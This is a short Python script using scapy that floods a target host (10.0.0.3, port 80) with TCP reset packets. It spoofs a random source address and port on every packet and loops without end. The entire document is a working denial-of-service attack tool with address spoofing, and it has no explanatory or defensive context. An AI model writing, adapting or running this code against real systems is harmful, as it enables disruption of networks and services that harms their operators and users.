from scapy.all import *
import random

def rst_flood(target_ip, target_port):
    while True:
        ip = IP(src="10.0.0.%d" % random.randint(10, 250), dst=target_ip)
        tcp = TCP(sport=random.randint(1024,65535), dport=target_port, flags="R")
        pkt = ip/tcp
        send(pkt, verbose=False)

if __name__ == "__main__":
    rst_flood("10.0.0.3", 80)
